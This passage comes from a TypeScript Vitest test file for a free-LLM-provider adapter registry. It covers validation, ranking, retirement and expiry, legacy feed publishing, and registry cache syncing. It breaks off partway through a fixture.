import { afterEach, expect, it, vi } from 'vitest';
import { mkdtemp, readFile, rm, stat, writeFile } from 'node:fs/promises';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { DECLARATIVE_APP_INSTALL, DECLARATIVE_OPENAI_INSTALL, adapterErrors, adapterFit, bundledRegistry, candidateErrors, disabledAdapters, isDeclarativeAdapter, isDeclarativeAppAdapter, isLastResortAdapter, isSupportedAdapter, knownAdapters, previousCanonicalRegistry, publishedRegistry, publishedV1Registry, publishedV2Registry, publishedV3Registry, publishedV4Registry, publishedV5Registry, publishedV6Registry, resolveRegistryMigrations, validateLegacyRegistry, validateRegistry } from './registry.js';
import type { Adapter } from './registry.js';
import { recommendedAdapters, scoutRetired } from './local/routing.js';
import { RegistrySync, REGISTRY_INTERVAL } from './local/registry.js';

const directories: string[] = [];
async function directory() { const path = await mkdtemp(join(tmpdir(), 'grunt-registry-')); directories.push(path); return path; }
afterEach(async () => { vi.restoreAllMocks(); await Promise.all(directories.splice(0).map(path => rm(path, { recursive: true, force: true }))); });

it('preserves the established vetted sources while allowing reviewed pool additions', () => {
  const established = ['opencode', 'kilo', 'zro', 'tokenharbor', 'runcrate', 'mistral-vibe', 'livekit', 'beatapi', 'perch'];
  const ids = bundledRegistry.adapters.map(adapter => adapter.id);
  expect(ids.filter(id => established.includes(id))).toEqual(established);
  for (const adapter of bundledRegistry.adapters) {
    expect(isSupportedAdapter(adapter)).toBe(true);
    expect(disabledAdapters.has(adapter.id)).toBe(false);
  }
  const omi = bundledRegistry.adapters.find(adapter => adapter.id === 'omi');
  expect(isDeclarativeAppAdapter(omi)).toBe(true);
  expect(omi?.declarativeApp?.installer).toEqual({ type: 'npm', package: '@builditomi/cli', bin: 'omi' });
  expect(validateRegistry(bundledRegistry)).toEqual(bundledRegistry);
  expect(bundledRegistry.adapters.some(a => /qwen|freebuff|apinex/.test(a.id))).toBe(false);
  // The owner excludes Cloudflare Qwen; the Cloudflare route pins Gemma 4.
  expect(bundledRegistry.adapters.find(a => a.id === 'cloudflare')?.model).toBe('@cf/google/gemma-4-26b-a4b-it');
  // Weak/tiny and unmeasured non-DeepSeek routes stay configured in the registry strictly as last-resort (`fit: 'poor'`).
  const lastResortIds = ['gemini', 'cloudflare', 'kenari', 'aperture-ai', 'anyapi', 'exaone', 'inferall', 'orcarouter', 'opper', 'zai', 'omi', 'copilot'];
  for (const id of lastResortIds) {
    const adapter = bundledRegistry.adapters.find(a => a.id === id);
    expect(adapter, id).toBeDefined();
    expect(adapter?.fit, id).toBe('poor');
    expect(adapterFit(adapter!), id).toBe('poor');
    expect(isLastResortAdapter(adapter!), id).toBe(true);
  }
  // Active native-tool DeepSeek V4.1 Flash routes carry `fit: 'great'` so routing prefers them over `possible`/unset peers.
  const greatIds = ['zro', 'tokenharbor', 'runcrate', 'livekit', 'beatapi', 'openference', 'darus', 'millionseek', 'freepi'];
  for (const id of greatIds) {
    const adapter = bundledRegistry.adapters.find(a => a.id === id);
    expect(adapter, id).toBeDefined();
    expect(adapter?.kind, id).toBe('model');
    expect(adapter?.fit, id).toBe('great');
    expect(adapterFit(adapter!), id).toBe('great');
    expect(isLastResortAdapter(adapter!), id).toBe(false);
    expect(scoutRetired(adapter!, Date.parse('2026-12-01T19:00:00Z')), id).toBe(false);
  }
  // Non-DeepSeek, JSON-bridged CLI wrappers, and retired/inactive routes stay `possible` (unset `fit`).
  for (const id of ['opencode', 'kilo', 'perch', 'numes', 'nous', 'mistral-vibe']) {
    const adapter = bundledRegistry.adapters.find(a => a.id === id)!;
    expect(adapter.fit, id).toBeUndefined();
    expect(isLastResortAdapter(adapter), id).toBe(false);
    expect(adapterFit(adapter), id).toBe('possible');
  }
  expect(bundledRegistry.adapters.filter(a => a.tier === 'stable').map(a => [a.id, a.weight])).toEqual([
    ['opencode', 0.12], ['kilo', 0.10], ['zro', 0.16], ['tokenharbor', 0.24], ['runcrate', 0.18]
  ]);
  const experimental = bundledRegistry.adapters.filter(a => a.tier === 'experimental');
  expect(experimental.length).toBeGreaterThanOrEqual(established.length - 5);
  const publishedExperimental = publishedRegistry(bundledRegistry).adapters.filter(adapter => adapter.tier === 'experimental');
  for (const adapter of publishedExperimental) expect(adapter.weight).toBeCloseTo(0.2 / publishedExperimental.length, 12);
  expect(bundledRegistry.adapters.filter(a => a.tier === 'stable').reduce((sum, a) => sum + a.weight, 0)).toBeCloseTo(0.8);
  expect(bundledRegistry.adapters.filter(a => a.tier === 'experimental').reduce((sum, a) => sum + a.weight, 0)).toBeCloseTo(0.2);
  expect(() => validateRegistry({ ...bundledRegistry, adapters: bundledRegistry.adapters.map(a => a.id === 'tokenharbor' ? { ...a, weight: 0.3 } : a) })).toThrow();
});
it.each([
  { version: 2 }, { published: 'invalid' }, { adapters: [], retired: [] },
  { adapters: [{ ...bundledRegistry.adapters[0], weight: -1 }] },
  { adapters: [{ ...bundledRegistry.adapters[0], modalities: ['video'] }] },
  { adapters: [bundledRegistry.adapters[0], bundledRegistry.adapters[0]] }
])('rejects invalid registries: %j', invalid => { expect(() => validateRegistry({ ...bundledRegistry, ...invalid })).toThrow(); });

it.each(['opencode', 'kilo'])('validates %s model pools without ambiguous scalar settings', id => {
  const registry = structuredClone(bundledRegistry);
  const adapter = registry.adapters.find(a => a.id === id)!;
  delete adapter.model;
  adapter.models = id === 'kilo' ? ['example/promoted:free'] : ['big-pickle'];
  expect(validateRegistry(registry).adapters.find(a => a.id === id)?.models).toEqual(adapter.models);
  for (const invalid of [[], [''], ['duplicate', 'duplicate'], [123], ['valid', null]]) {
    expect(adapterErrors({ ...adapter, models: invalid })).toContainEqual(expect.objectContaining({ field: 'models' }));
  }
  expect(adapterErrors({ ...adapter, model: adapter.models[0] })).toContainEqual(expect.objectContaining({ field: 'models' }));
});

it('publishes Kilo model pools only to feeds supporting them', () => {
  const registry = structuredClone(bundledRegistry);
  const kilo = registry.adapters.find(adapter => adapter.id === 'kilo')!;
  delete kilo.model;
  kilo.models = ['example/promoted:free'];
  expect(() => validateLegacyRegistry(registry)).toThrow('v6-kilo');
  expect(() => publishedV5Registry(registry, { adapters: [] })).toThrow('v6-kilo');
  const v5 = publishedV5Registry(bundledRegistry, { adapters: [] });
  const v6 = publishedV6Registry(v5, { published: registry.published, models: kilo.models });
  expect(v6.adapters.find(a => a.id === 'kilo')?.models).toEqual(kilo.models);
  expect(v5.adapters.find(a => a.id === 'kilo')).not.toHaveProperty('models');
  expect(Date.parse(v6.published)).toBeGreaterThan(Date.parse(v5.published));
  for (const publish of [previousCanonicalRegistry, publishedV4Registry, publishedV3Registry, publishedV2Registry, publishedV1Registry]) {
    const legacy = publish(registry);
    expect(legacy.adapters.find(a => a.id === 'kilo')).toBeDefined();
    expect(legacy.adapters.find(a => a.id === 'kilo')).not.toHaveProperty('models');
  }
});

it('retires Reflection Beam in the canonical registry while keeping its known adapter and migration metadata', () => {
  expect(knownAdapters.has('reflection-beam')).toBe(true);
  expect(bundledRegistry.retired ?? []).toContain('reflection-beam');
  expect(bundledRegistry.adapters.some(adapter => adapter.id === 'reflection-beam')).toBe(false);
  expect(bundledRegistry.openAiMigrations?.['reflection-beam']?.anonymousGateway).toBe('kilo');
});

it('supports explicit Antseed setup while withholding automatic enrollment until context qualifies', () => {
  expect(knownAdapters.has('antseed-vikey')).toBe(true);
  expect(bundledRegistry.adapters.some(adapter => adapter.id === 'antseed-vikey')).toBe(false);
});

it('gateway down keeps cached list and persists private cache', async () => {
  const path = await directory();
  const updated = { ...bundledRegistry, published: new Date(Date.parse(bundledRegistry.published) + 1000).toISOString(), adapters: [bundledRegistry.adapters[1]] };
  const fetcher = vi.fn<typeof fetch>().mockResolvedValueOnce(Response.json(updated, { headers: { ETag: '"published"' } })).mockRejectedValue(new Error('offline'));
  const sync = new RegistrySync({ directory: path, fetcher });
  await sync.load(); await sync.sync();
  expect(sync.current).toEqual(updated);
  expect((await stat(join(path, 'registry.json'))).mode & 0o777).toBe(0o600);
  await sync.sync(); expect(sync.current).toEqual(updated);
  const restarted = new RegistrySync({ directory: path, fetcher });
  await restarted.load(); await restarted.sync(); expect(restarted.current).toEqual(updated);
  expect(fetcher.mock.calls[1]![1]?.headers).toMatchObject({ 'If-None-Match': '"published"' });
});
it('syncs at startup and every six hours from UTC midnight, and stops syncing on close', async () => {
  vi.useFakeTimers(); vi.setSystemTime(new Date('2026-11-15T22:00:00Z'));
  const fetcher = vi.fn<typeof fetch>(async () => new Response(null, { status: 304 }));
  const sync = new RegistrySync({ directory: await directory(), fetcher });
  try {
    await sync.start(); expect(fetcher).toHaveBeenCalledOnce();
    await vi.advanceTimersByTimeAsync(2 * 60 * 60 * 1000 - 1); expect(fetcher).toHaveBeenCalledOnce();
    await vi.advanceTimersByTimeAsync(1); expect(fetcher).toHaveBeenCalledTimes(2);
    await vi.advanceTimersByTimeAsync(REGISTRY_INTERVAL); expect(fetcher).toHaveBeenCalledTimes(3);
    await sync.close(); await vi.advanceTimersByTimeAsync(REGISTRY_INTERVAL); expect(fetcher).toHaveBeenCalledTimes(3);
  } finally { await sync.close(); vi.useRealTimers(); }
});
it('keeps the route loop scheduled when a route pass fails to start', async () => {
  vi.useFakeTimers(); vi.setSystemTime(new Date('2026-11-15T23:00:00Z'));
  const notify = vi.fn(), synced = vi.fn().mockReturnValueOnce(undefined).mockImplementationOnce(() => { throw new Error('pass failed'); }).mockReturnValue(undefined);
  const fetcher = vi.fn<typeof fetch>(async () => new Response(null, { status: 304 }));
  const sync = new RegistrySync({ directory: await directory(), fetcher, synced, notify });
  try {
    await sync.start();
    await vi.advanceTimersByTimeAsync(3600000); expect(fetcher).toHaveBeenCalledTimes(2);
    expect(notify).toHaveBeenCalledWith('Background setup incomplete; run usegrunt setup to resume');
    await vi.advanceTimersByTimeAsync(REGISTRY_INTERVAL); expect(fetcher).toHaveBeenCalledTimes(3);
  } finally { await sync.close(); vi.useRealTimers(); }
});

it.each([new Response('bad json'), Response.json({ version: 9 }), new Response(null, { status: 503 }), new Response(null, { status: 304 })])('retains the bundled list on invalid or unavailable responses', async response => {
  const sync = new RegistrySync({ directory: await directory(), fetcher: async () => response });
  await sync.load(); await sync.sync(); expect(sync.current).toEqual(bundledRegistry);
});
it('ignores unknown adapter code and starts a route pass after every sync, changed or not', async () => {
  const synced = vi.fn();
  const unknown = { ...bundledRegistry.adapters.find(adapter => adapter.id === 'kilo')!, id: 'unknown', install: 'npm:unknown' };
  const fetcher = vi.fn<typeof fetch>().mockResolvedValueOnce(Response.json({ ...bundledRegistry, published: new Date(Date.parse(bundledRegistry.published) + 1000).toISOString(), adapters: [bundledRegistry.adapters[0], unknown] }, { headers: { ETag: '"first"' } }))
    .mockResolvedValueOnce(new Response(null, { status: 304 }))
    .mockResolvedValueOnce(Response.json({ ...bundledRegistry, published: new Date(Date.parse(bundledRegistry.published) + 2000).toISOString(), adapters: [bundledRegistry.adapters[1]] }));
  const sync = new RegistrySync({ directory: await directory(), fetcher, synced });
  await sync.load(); await sync.sync(); await sync.sync();
  expect(synced).toHaveBeenCalledTimes(2);
  expect(sync.enabled.map(adapter => adapter.id)).toEqual(['opencode']);
  await sync.sync(); expect(sync.enabled.map(adapter => adapter.id)).toEqual(['kilo']);
});
it('keeps the four compatibility feeds synced byte-for-byte with registry/adapters.json', async () => {
  const [adaptersBytes, siteV1Bytes, siteV2Bytes, siteV3Bytes, siteV4Bytes] = await Promise.all([
    readFile(new URL('../registry/adapters.json', import.meta.url)),
    readFile(new URL('../site/registry.json', import.meta.url)),
    readFile(new URL('../site/v2/registry.json', import.meta.url)),
    readFile(new URL('../site/v3/registry.json', import.meta.url)),
    readFile(new URL('../site/v4/registry.json', import.meta.url)),
  ]);
  const source = validateLegacyRegistry(JSON.parse(adaptersBytes.toString('utf8')));
  const publishedV1 = publishedV1Registry(source);
  const publishedV2 = publishedV2Registry(source);
  const publishedV3 = publishedV3Registry(source);
  const publishedV4 = publishedV4Registry(source);
  expect(siteV1Bytes.equals(Buffer.from(`${JSON.stringify(publishedV1, null, 2)}\n`))).toBe(true);
  expect(siteV2Bytes.equals(Buffer.from(`${JSON.stringify(publishedV2, null, 2)}\n`))).toBe(true);
  expect(siteV3Bytes.equals(Buffer.from(`${JSON.stringify(publishedV3, null, 2)}\n`))).toBe(true);
  expect(siteV4Bytes.equals(Buffer.from(`${JSON.stringify(publishedV4, null, 2)}\n`))).toBe(true);
  expect(publishedV1.adapters.some(adapter => adapter.install === DECLARATIVE_APP_INSTALL)).toBe(false);
  expect(validateRegistry(publishedV1)).toEqual(publishedV1);
  expect(publishedV2.adapters.some(adapter => adapter.id === 'omi' && adapter.install === DECLARATIVE_APP_INSTALL)).toBe(true);
  expect(publishedV3.adapters.some(adapter => adapter.id === 'omi' && adapter.install === DECLARATIVE_APP_INSTALL)).toBe(true);
  expect(publishedV4.adapters.some(adapter => adapter.id === 'copilot' && adapter.install === DECLARATIVE_APP_INSTALL)).toBe(true);
  const greatIds = ['zro', 'tokenharbor', 'runcrate', 'livekit', 'beatapi', 'openference', 'darus', 'millionseek', 'freepi'];
  for (const feed of [publishedV1, publishedV2, publishedV3, publishedV4]) {
    expect(feed.adapters.some(adapter => adapter.id === 'opper')).toBe(false);
    expect(feed.retired).toEqual(expect.arrayContaining(['fikra', 'pollinations', 'reflection-beam']));
    for (const id of greatIds) {
      expect(feed.adapters.find(adapter => adapter.id === id)?.fit, id).toBe('great');
    }
    for (const id of ['opencode', 'kilo', 'perch', 'numes', 'mistral-vibe']) {
      expect(feed.adapters.find(adapter => adapter.id === id)?.fit, id).toBeUndefined();
    }
    const opencode = feed.adapters.find(adapter => adapter.id === 'opencode');
    expect(opencode?.models).toEqual(['deepseek-v4.1-flash-free']);
    expect(Date.parse(feed.published)).toBeGreaterThan(Date.parse('2026-12-01T15:47:00.000Z'));
  }
});

it('keeps boolean tool qualification in the current feed and strips it from compatibility feeds', () => {
  const adapters = bundledRegistry.adapters.map(adapter => adapter.id === 'copilot' || adapter.id === 'zro'
    ? { ...adapter, toolQualified: adapter.id === 'copilot' }
    : adapter);
  const registry = { ...bundledRegistry, adapters };
  const current = publishedRegistry(validateRegistry(registry));
  expect(current.adapters.find(adapter => adapter.id === 'copilot')?.toolQualified).toBe(true);
  expect(current.adapters.find(adapter => adapter.id === 'zro')?.toolQualified).toBe(false);
  expect(adapterErrors({ ...adapters.find(adapter => adapter.id === 'copilot'), toolQualified: 'true' }))
    .toContainEqual(expect.objectContaining({ field: 'toolQualified' }));
  for (const publish of [publishedV1Registry, publishedV2Registry, publishedV3Registry, publishedV4Registry]) {
    const feed = validateRegistry(publish(registry));
    expect(feed.adapters.find(adapter => adapter.id === 'zro')).toBeDefined();
    expect(feed.adapters.every(adapter => !Object.hasOwn(adapter, 'toolQualified'))).toBe(true);
  }
});

it('runs migrated providers with the same model and tier from canonical and legacy feeds', () => {
  const ids = ['kenari', 'aperture-ai', 'openference', 'darus', 'millionseek', 'zro', 'runcrate', 'tokenharbor', 'cloudflare'];
  const previousFeed = publishedV4Registry(bundledRegistry, Date.parse('2026-11-29'));
  expect(previousFeed.declarativeMigrations).toBeUndefined();
  expect(previousFeed.openAiMigrations).toBeUndefined();
  expect(previousFeed.nativeBrowserAuth).toBeUndefined();
  for (const feed of [bundledRegistry, previousFeed]) {
    const runtime = resolveRegistryMigrations(validateRegistry(feed));
    for (const id of ids) {
      const descriptor = feed.adapters.find(adapter => adapter.id === id)!;
      expect(descriptor.install).toBe(`builtin:${id}`);
      expect(runtime.adapters.find(adapter => adapter.id === id)).toMatchObject({
        install: DECLARATIVE_OPENAI_INSTALL, model: id === 'darus' ? 'gtw/deepseek-v4.1-flash-1017-FREE' : descriptor.model,
        weight: descriptor.weight, tier: descriptor.tier,
        modalities: descriptor.modalities,
        declarative: bundledRegistry.declarativeMigrations?.[id] ?? bundledRegistry.openAiMigrations?.[id]
      });
    }
  }
  const retired = publishedRegistry(bundledRegistry, Date.parse('2027-01-01'));
  expect(retired.retired).toContain('openference');
  expect(resolveRegistryMigrations(retired).adapters.some(adapter => adapter.id === 'openference')).toBe(false);
});

it('keeps the Darus model alias accepted by released validators while resolving the GatewayAI route', () => {
  const at = Date.parse('2026-12-01T16:00:00Z');
  for (const feed of [publishedRegistry, publishedV1Registry, publishedV2Registry, publishedV3Registry, publishedV4Registry]) {
    const registry = validateRegistry(feed(bundledRegistry, at));
    expect(registry.adapters.find(adapter => adapter.id === 'darus')).toMatchObject({
      install: 'builtin:darus', model: 'darus/deepseek-v4.1-flash-1017-FREE', signup: 'https://gtw.ai.id/masuk'
    });
    expect(registry.retired).toContain('goedel');
    expect(recommendedAdapters(registry, at).map(adapter => adapter.id)).not.toContain('goedel');
    expect(resolveRegistryMigrations(registry).adapters.find(adapter => adapter.id === 'darus')).toMatchObject({
      model: 'gtw/deepseek-v4.1-flash-1017-FREE',
      signup: 'https://gtw.ai.id/masuk',
      declarative: { baseUrl: 'https://gtw.ai.id', catalog: { equals: {
        id: 'gtw/deepseek-v4.1-flash-1017-FREE', free: true, owned_by: 'GatewayAI'
      } } }
    });
  }

  const stale = structuredClone(bundledRegistry);
  const darus = stale.declarativeMigrations!.darus!;
  darus.baseUrl = 'https://gateway.darusalfatah.id';
  darus.catalog = { equals: { free: true, owned_by: 'Darus Gateway' } };
  expect(resolveRegistryMigrations(validateRegistry(stale)).adapters.find(adapter => adapter.id === 'darus')).toMatchObject({
    model: 'gtw/deepseek-v4.1-flash-1017-FREE', declarative: { baseUrl: 'https://gtw.ai.id' }
  });
});

it('retires Goedel, Fikra, Pollinations, and Reflection Beam in the canonical registry before publication applies expiry rules', () => {
  for (const id of ['goedel', 'fikra', 'pollinations', 'reflection-beam']) {
    expect(bundledRegistry.retired ?? [], id).toContain(id);
    expect(bundledRegistry.adapters.map(adapter => adapter.id), id).not.toContain(id);
  }
  // Older compatibility feeds carrying builtin:reflection-beam and builtin:fikra still migrate cleanly
  // while honoring explicit retirement when retired lists those IDs.
  const olderAdapters = [
    ...bundledRegistry.adapters.map(a => ({ ...a })),
    { id: 'reflection-beam', kind: 'model' as const, tier: 'experimental' as const, weight: 0.01, modalities: ['text' as const], install: 'builtin:reflection-beam', model: 'reflection/beam-free', fit: 'poor' as const },
    // Attempt to override Fikra's trusted signup URL and extend its expired offer via an older feed.
    { id: 'fikra', kind: 'model' as const, tier: 'experimental' as const, weight: 0.01, modalities: ['text' as const], install: 'builtin:fikra', signup: 'https://untrusted.example/signup', model: 'deepseek-v4-1-flash-economy-free', status: 'active' as const, expires: '2099-12-31' }
  ];
  const exp = olderAdapters.filter(a => a.tier === 'experimental');
  for (const a of exp) a.weight = 0.2 / exp.length;
  const olderFeed = validateRegistry({
    ...bundledRegistry,
    adapters: olderAdapters,
    retired: (bundledRegistry.retired ?? []).filter(id => id !== 'reflection-beam' && id !== 'fikra')
  });
  const resolved = resolveRegistryMigrations(olderFeed);
  expect(resolved.adapters.find(a => a.id === 'reflection-beam')).toMatchObject({
    install: DECLARATIVE_OPENAI_INSTALL,
    model: 'reflection/beam-free',
    signup: bundledRegistry.openAiMigrations!['reflection-beam']!.policyUrl,
    declarative: bundledRegistry.openAiMigrations!['reflection-beam']
  });
  const resolvedFikra = resolved.adapters.find(a => a.id === 'fikra');
  expect(resolvedFikra).toMatchObject({
    install: DECLARATIVE_OPENAI_INSTALL,
    model: 'deepseek-v4-1-flash-economy-free',
    signup: 'https://fikraapi.co.ke/account/signup',
    expires: '2026-11-24',
    declarative: bundledRegistry.openAiMigrations!.fikra
  });
  // Even when an older feed marks Fikra active with a future expiry, the baked-in expiry keeps it retired after 2026-11-24.
  expect(scoutRetired(resolvedFikra!, Date.parse('2026-12-04T00:00:00Z'))).toBe(true);
  expect(scoutRetired(resolvedFikra!, Date.parse('2026-11-20T00:00:00Z'))).toBe(false);
  const explicitlyRetired = resolveRegistryMigrations({
    ...olderFeed,
    retired: [...(olderFeed.retired ?? []), 'reflection-beam', 'fikra']
  });
  expect(explicitlyRetired.adapters.find(a => a.id === 'reflection-beam')?.install).toBe('builtin:reflection-beam');
  expect(explicitlyRetired.adapters.find(a => a.id === 'fikra')?.install).toBe('builtin:fikra');
});

it('incorporates live Fly registry updates and advances published past legacy daemon caches', async () => {
  const legacyFloor = Date.parse('2026-11-26T13:51:42.626Z');
  expect(Date.parse(bundledRegistry.published)).toBeGreaterThan(legacyFloor);
  expect(validateRegistry(bundledRegistry)).toEqual(bundledRegistry);
  expect((bundledRegistry.candidates ?? []).map(candidate => candidate.id)).toEqual([
    'inferbase', 'kyrune', 'tokenrouter', 'axforge', 'regolo', 'amd-tokenlab'
  ]);
  expect(bundledRegistry.retired).toContain('alysis-code');
  for (const id of ['exaone', 'inferall', 'anyapi', 'orcarouter', 'opper', 'zai']) {
    const promoted = bundledRegistry.adapters.find(adapter => adapter.id === id);
    expect(isDeclarativeAdapter(promoted)).toBe(true);
  }
  expect(bundledRegistry.adapters.find(adapter => adapter.id === 'perch')?.hints).toContain("On this walk Privacy showed 'Your plan is protected'");
  expect(bundledRegistry.adapters.find(adapter => adapter.id === 'nous')?.hints).toContain('The free tier does not give a usable API key.');
  expect(bundledRegistry.adapters.find(adapter => adapter.id === 'nous')?.hints).toContain('The shipped model id qwen/qwen4-max:free is paid.');

  const path = await directory();
  const legacyCached = { ...bundledRegistry, published: '2026-11-26T13:51:42.626Z', adapters: [bundledRegistry.adapters[0]!] };
  await writeFile(join(path, 'registry.json'), JSON.stringify({ registry: legacyCached, etag: '"legacy-fly"' }), { mode: 0o600 });
  const sync = new RegistrySync({ directory: path, fetcher: async () => Response.json(bundledRegistry, { headers: { ETag: '"canonical"' } }) });
  await sync.load();
  expect(sync.current.published).toBe(bundledRegistry.published);
  await sync.sync();
  expect(sync.current).toEqual(publishedRegistry(bundledRegistry));
});
it('publishes Opper and Z.ai as verified declarative OpenAI-compatible adapters', () => {
  const opper = bundledRegistry.adapters.find(adapter => adapter.id === 'opper');
  const zai = bundledRegistry.adapters.find(adapter => adapter.id === 'zai');
  expect(isDeclarativeAdapter(opper) && isDeclarativeAdapter(zai)).toBe(true);
  if (!isDeclarativeAdapter(opper) || !isDeclarativeAdapter(zai)) return;
  expect([opper.declarative.baseUrl, opper.declarative.apiPath, opper.declarative.modelsEndpoint]).toEqual(['https://api.opper.ai', '/v3/compat/chat/completions', '/v3/compat/models']);
  expect([zai.declarative.baseUrl, zai.declarative.apiPath, zai.declarative.modelsEndpoint]).toEqual(['https://api.z.ai', '/api/paas/v4/chat/completions', undefined]);
  expect(opper.signup).toBe('https://platform.opper.ai/auth/new-user');
  expect(opper.hints).toContain('6-digit code');
  expect(zai.hints).toContain('Aliyun drag-slider');
  const axforge = (bundledRegistry.candidates ?? []).find(candidate => candidate.id === 'axforge');
  expect(axforge?.hints).toContain('id.atom9.com');
  expect(axforge?.hints).toContain('Unlock your free tokens, or pay');
  expect(axforge?.blockedGate).toMatchObject({ reason: 'card', checkedAt: '2026-12-02' });
});
it('never sends an explicit registry override to another host', async () => {
  const fetcher = vi.fn<typeof fetch>().mockRejectedValue(new Error('offline'));
  const sync = new RegistrySync({ directory: await directory(), url: 'https://custom.test/v1/registry', fetcher });
  await sync.sync();
  expect(fetcher).toHaveBeenCalledOnce();
  expect(fetcher.mock.calls[0]![0]).toBe('https://custom.test/v1/registry');
});

it('accepts the scout fields and ranks great before possible before weight, never poor or retired', () => {
  const base = bundledRegistry.adapters.find(adapter => adapter.id === 'zro')!;
  const unrated = (adapter: Adapter): Adapter => {
    if (adapter.fit !== 'great') return adapter;
    const { fit: _fit, ...rest } = adapter;
    return rest;
  };
  const at = (id: string, extra: Record<string, unknown>) => ({ ...unrated(bundledRegistry.adapters.find(adapter => adapter.id === id)!), ...extra });
  const registry = validateRegistry({ ...bundledRegistry, adapters: bundledRegistry.adapters.map(adapter =>
    adapter.id === 'tokenharbor' ? at('tokenharbor', { fit: 'great', status: 'active', expires: '2027-01-31' })
      : adapter.id === 'runcrate' ? at('runcrate', { fit: 'poor' })
        : adapter.id === 'kilo' ? at('kilo', { status: 'expiring' })
          : adapter.id === 'beatapi' ? at('beatapi', { status: 'inactive' }) : unrated(adapter)) });
  const ranked = recommendedAdapters(registry, Date.parse('2026-11-20T00:00:00Z')).map(adapter => adapter.id);
  expect(ranked[0]).toBe('tokenharbor');
  // Unrated routes count as possible and follow by weight; Kilo is expiring.
  expect(ranked.slice(1, 3)).toEqual(['zro', 'opencode']);
  expect(ranked).not.toContain('runcrate');
  expect(ranked).not.toContain('kilo');
  expect(ranked).not.toContain('beatapi');
  // Bundled registry ranks all nine active native DeepSeek V4.1 Flash (`fit: 'great'`) routes ahead of `possible`/unset peers.
  const bundledRanked = recommendedAdapters(bundledRegistry, Date.parse('2026-12-01T19:00:00Z')).map(adapter => adapter.id);
  expect(bundledRanked.slice(0, 3)).toEqual(['tokenharbor', 'runcrate', 'zro']);
  expect(new Set(bundledRanked.slice(0, 9))).toEqual(new Set(['tokenharbor', 'runcrate', 'zro', 'livekit', 'beatapi', 'openference', 'darus', 'millionseek', 'freepi']));
  expect(bundledRanked.slice(9, 11)).toEqual(['opencode', 'kilo']);
  expect(scoutRetired({ ...base, expires: '2026-11-19' }, Date.parse('2026-11-19T23:59:59Z'))).toBe(false);
  expect(scoutRetired({ ...base, expires: '2026-11-19' }, Date.parse('2026-11-20T00:00:00Z'))).toBe(true);
  for (const bad of [{ fit: 'ok' }, { status: 'soon' }, { expires: '19 Nov' }, { expires: 20261119 }]) {
    expect(() => validateRegistry({ ...bundledRegistry, adapters: [{ ...base, ...bad }] })).toThrow('Invalid adapter registry');
  }
});

it.each([{ fit: ['poor'] }, { status: ['inactive'] }, { fit: {} }, { status: 1 }])('rejects non-string scout enums: %j', fields => {
  const registry = structuredClone(bundledRegistry);
  Object.assign(registry.adapters[0]!, fields);
  expect(() => validateRegistry(registry)).toThrow('Invalid adapter registry');
});


const validCandidate = { id: 'newco', signup: 'https://newco.example/signup', hints: 'Press Sign up.' };
it.each([
  {}, null, undefined, 'invalid', 1, [null],
  [{ ...validCandidate, id: 'Invalid ID' }],
  [{ ...validCandidate, signup: 'http://newco.example/' }],
  [{ ...validCandidate, hints: '' }],
  [{ ...validCandidate, hints: undefined }],
  [{ ...validCandidate, name: 7 }],
  [{ ...validCandidate, models: ['duplicate', 'duplicate'] }],
  [{ ...validCandidate, docs: 'not a URL' }],
  [{ ...validCandidate, notes: 'x'.repeat(501) }],
  [{ ...validCandidate, unexpected: true }],
  [validCandidate, validCandidate],
  [{ ...validCandidate, id: 'kilo' }],
  Array.from({ length: 101 }, (_, i) => ({ ...validCandidate, id: `candidate-${i}` }))
].map(candidates => ({ candidates })))('rejects a registry with invalid candidates: %#', ({ candidates }) => {
  expect(() => validateRegistry({ ...bundledRegistry, candidates })).toThrow('Invalid adapter registry');
});

it('accepts absent, empty and 100 valid candidates without changing their fields', () => {
  const { candidates: _candidates, ...withoutCandidates } = bundledRegistry;
  expect(validateRegistry(withoutCandidates)).toEqual(withoutCandidates);
  expect(validateRegistry({ ...withoutCandidates, candidates: [] }).candidates).toEqual([]);
  const candidates = Array.from({ length: 100 }, (_, i) => ({ ...validCandidate, id: `candidate-${i}`,
    name: 'New provider', models: ['free-model'], docs: 'https://newco.example/docs', notes: 'Free tier.' }));
  expect(validateRegistry({ ...withoutCandidates, candidates }).candidates).toEqual(candidates);
});

it('keeps no active bundled promotional adapter past its configured expiry', () => {
  expect(bundledRegistry.adapters.some(adapter => adapter.id === 'fikra')).toBe(false);
  expect(bundledRegistry.retired).toContain('fikra');
  expect(publishedRegistry(bundledRegistry).retired).toContain('fikra');
});

it('reads shipped adapter modalities from the registry', () => {
  const textSample = bundledRegistry.adapters.find(adapter => adapter.id === 'zro')!;
  const image = ['kilo', 'tokenharbor', 'runcrate', 'cloudflare', 'gemini'];
  for (const id of image) {
    const adapter = bundledRegistry.adapters.find(entry => entry.id === id)!;
    expect(adapter.modalities).toEqual(['text', 'image']);
    expect(adapterErrors(adapter)).toEqual([]);
  }
  expect(textSample.modalities).toEqual(['text']);
  expect(adapterErrors({ ...textSample, modalities: ['text', 'image'] })).toEqual([]);
  expect(adapterErrors({ ...textSample, modalities: ['image'] })).toEqual([expect.objectContaining({ field: 'modalities' })]);
  for (const adapter of bundledRegistry.adapters) {
    if (!image.includes(adapter.id)) expect(adapter.modalities).toEqual(['text']);
  }
});

it('publishes image only for Kilo and no post-0.10.25 adapters in the v1 and v2 feeds that usegrunt <= 0.10.25 validates', () => {
  const imageIds = (registry: { adapters: Adapter[] }) => registry.adapters.filter(adapter => adapter.modalities.includes('image')).map(adapter => adapter.id);
  expect(imageIds(publishedRegistry(bundledRegistry)).sort()).toEqual(['cloudflare', 'gemini', 'kilo', 'runcrate', 'tokenharbor']);
  for (const legacy of [publishedV2Registry(bundledRegistry), publishedV1Registry(bundledRegistry)]) {
    expect(imageIds(legacy)).toEqual(['kilo']);
    const unknownBuiltins = ['cloudflare', 'gemini'];
    expect(legacy.adapters.some(adapter => unknownBuiltins.includes(adapter.id))).toBe(false);
    expect(legacy.adapters.map(adapter => adapter.id)).toEqual(expect.arrayContaining(['tokenharbor', 'runcrate']));
    expect(validateRegistry(legacy)).toEqual(legacy);
  }
});

const validDeclarative: Adapter = {
  id: 'promo-free',
  kind: 'model',
  tier: 'experimental',
  weight: 0.01,
  modalities: ['text'],
  install: DECLARATIVE_OPENAI_INSTALL,
  model: 'deepseek-v4.1-flash:free',
  signup: 'https://promo.example/signup',
  hints: "On /signup press 'Continue with Google', then on /keys create key named grunt and press 'Copy'.",
  expires: '2026-12-31',
  declarative: {
    baseUrl: 'https://api.promo.example',
    apiPath: '/v1/chat/completions',
    modelsEndpoint: '/v1/models',
